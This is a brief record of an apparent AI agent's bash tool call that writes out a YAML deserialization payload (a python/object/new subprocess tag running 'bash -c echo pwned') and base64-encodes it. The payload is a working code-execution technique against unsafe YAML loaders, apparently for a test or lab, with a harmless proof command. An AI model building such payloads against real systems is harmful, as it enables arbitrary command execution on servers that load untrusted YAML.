# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"printf -- '- !!python/object/new:subprocess.check_output\\n  args:\\n  - [\"bash\",\"-c\",\"echo pwned\"]\\n' | base64 -w0"},"identifier":"encode_echo_yaml"}
```

